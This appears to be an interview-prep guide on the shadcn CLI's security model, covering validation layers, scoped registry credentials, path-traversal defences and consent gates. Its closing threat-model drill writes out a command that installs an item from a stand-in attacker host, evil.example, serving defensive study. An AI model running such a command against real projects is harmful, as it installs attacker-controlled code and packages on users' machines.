# Validation, Auth, and Permissions

This system has an **inverted trust model** and interviewers find it delightful when you name it: there are no user accounts to protect. The CLI *authenticates to* registries (outbound credentials), and the resource being *authorized* is the user's own filesystem against hostile registry data. Authn = "prove who you are"; authz = "what may you touch" — both exist here, just pointing in unusual directions.

## The validation map (every layer, in order of execution)

| # | Layer | What's validated | Anchor | On failure |
| --- | --- | --- | --- | --- |
| 1 | argv | flags/args shape | [add.ts:65-69](../../../packages/shadcn/src/commands/add.ts#L65-L69) `addOptionsSchema.parse` | zod throw → `handleError` |
| 2 | project config | `components.json` strict shape | [rawConfigSchema](../../../packages/shadcn/src/registry/schema.ts#L28-L62) via getConfig; registries-only parse at [api.ts:143-151](../../../packages/shadcn/src/registry/api.ts#L143-L151) | `ConfigParseError` |
| 3 | registry names | `@namespace/item` grammar | [parser.ts:2-24](../../../packages/shadcn/src/registry/parser.ts#L2-L24); config keys must start `@` ([schema.ts:21-26](../../../packages/shadcn/src/registry/schema.ts#L21-L26)) | treated as plain item |
| 4 | registry config | URL contains `{name}`; validator module | [schema.ts:6-19](../../../packages/shadcn/src/registry/schema.ts#L6-L19); [validator.ts](../../../packages/shadcn/src/registry/validator.ts) called at [builder.ts:44](../../../packages/shadcn/src/registry/builder.ts#L44) | config error with guidance |
| 5 | preflight | cwd exists, config present, project shape | [preflights/preflight-add.ts](../../../packages/shadcn/src/preflights/preflight-add.ts) | keyed error record → recovery prompts |
| 6 | network payload | every item ⇒ `registryItemSchema.parse` | [resolver.ts:80-104](../../../packages/shadcn/src/registry/resolver.ts#L80-L104); local files too ([fetcher.ts:146-149](../../../packages/shadcn/src/registry/fetcher.ts#L146-L149)) | `RegistryParseError` names the item |
| 7 | resolved tree | merged output re-validated | [resolver.ts:346-357](../../../packages/shadcn/src/registry/resolver.ts#L346-L357) | throw before any disk writes |
| 8 | **file targets** | path traversal defense | [is-safe-target.ts](../../../packages/shadcn/src/utils/is-safe-target.ts) at [add-components.ts:100-104, 447-462](../../../packages/shadcn/src/utils/add-components.ts#L447-L462) | abort install |
| 9 | overwrite consent | existing files require `--overwrite` or prompt | [update-files.ts](../../../packages/shadcn/src/utils/updaters/update-files.ts) skip/prompt machinery | file skipped, reported |
| 10 | publisher side | items validated before publishing | [build.ts:72-80](../../../packages/shadcn/src/commands/build.ts#L72-L80) | item skipped with log |

Pattern to articulate: **validate at every ownership change** — argv (user→program), config (disk→program), payload (network→program), tree (module→module), target (data→filesystem). Not "validate everywhere" — validate *at boundaries*, once each.

## Authentication (outbound)

- Credentials: env-substituted headers/params per registry ([builder.ts:78-96](../../../packages/shadcn/src/registry/builder.ts#L78-L96)); `.env` loaded from project cwd ([add.ts:71](../../../packages/shadcn/src/commands/add.ts#L71)).
- Scoping: headers attach per-exact-URL ([context.ts:16-20](../../../packages/shadcn/src/registry/context.ts#L16-L20), [fetcher.ts:52-58](../../../packages/shadcn/src/registry/fetcher.ts#L52-L58)) — a `@acme` token never rides a `@shadcn` request. That's **least privilege** applied to outbound calls; check any codebase you join for the equivalent (global axios defaults are the anti-pattern).
- Failure semantics: 401/403 map to distinct typed errors ([fetcher.ts:95-110](../../../packages/shadcn/src/registry/fetcher.ts#L95-L110)) — authn failure vs authz failure kept distinguishable for the user. Small thing; seniors notice it.

## Authorization (protecting the user's machine)

Threats and controls, since "the registry is untrusted input" is the whole game:
- **Path traversal** (hostile `target`): layered rejection ([is-safe-target.ts](../../../packages/shadcn/src/utils/is-safe-target.ts)) — null bytes, iterative decode, `..` patterns, control chars, drive letters, containment check. Runs *before* any write. Residual: Windows prefix-match nuance ([79-84](../../../packages/shadcn/src/utils/is-safe-target.ts#L79-L84), see [risk register](../09-reference/risk-register.md) R2).
- **Arbitrary code**: unsolvable by design — the product *is* installing code. The mitigations are consent-shaped: dry-run/diff/view preview ([add.ts:277-299](../../../packages/shadcn/src/commands/add.ts#L277-L299)), overwrite gates, and the visible-source ethos. Be ready to say "this is a *supply chain* trust decision the user makes when choosing a registry — same as choosing an npm dependency."
- **Destructive CSS overwrite** (themes/styles): explicit confirm ([add.ts:112-134](../../../packages/shadcn/src/commands/add.ts#L112-L134)).
- **Secrets hygiene**: committed config holds `${PLACEHOLDER}`s only ([env.ts](../../../packages/shadcn/src/registry/env.ts)); env files stay untracked; the env-var *names* travel in registry items ([schema.ts:143](../../../packages/shadcn/src/registry/schema.ts#L143)), values never do.

## What a junior misses vs what a senior checks

Junior misses: that validation layers 6 and 7 are *different* (item shape vs merged-tree shape); that the target check happens once per tree, pre-write, not per-write; that `.strict()` vs `.passthrough()` is a *policy choice* per schema.
Senior checks: every new file-write code path calls into layer 8 (grep `isSafeTarget` callers — there's exactly one; is that enough for `apply`/`migrate` paths? **investigate**); prompt gates have non-interactive bypasses (CI hangs otherwise); error messages don't echo secrets; and any *new* consumer of the fetch layer (like MCP) re-inherits auth correctly instead of reimplementing it.

## Drill

Threat-model `shadcn add https://evil.example/item.json` in five minutes: list what evil.example controls (JSON fields), and for each field, which table row above stops abuse or fails to. Self-grade — Basic: covers `target`. Solid: covers deps (they install npm packages — layer? none! npm install of attacker-chosen packages is *within* the trust decision), css injection, docs strings. Strong: articulates which residual risks are accepted-by-design vs gaps, and matches each accepted one to its consent mechanism.

Interview angle: IDOR/multi-tenant questions don't map here — *say so* and pivot: "this system's authz protects the filesystem from data, which is the same class of problem as SSRF/upload handling in a web app." Cross-links: [08/03 Q8](../08-interview-prep/03-api-and-data-modeling-questions.md), security checklist ([05/05](../05-quality-engineering/05-security-checklist.md)).
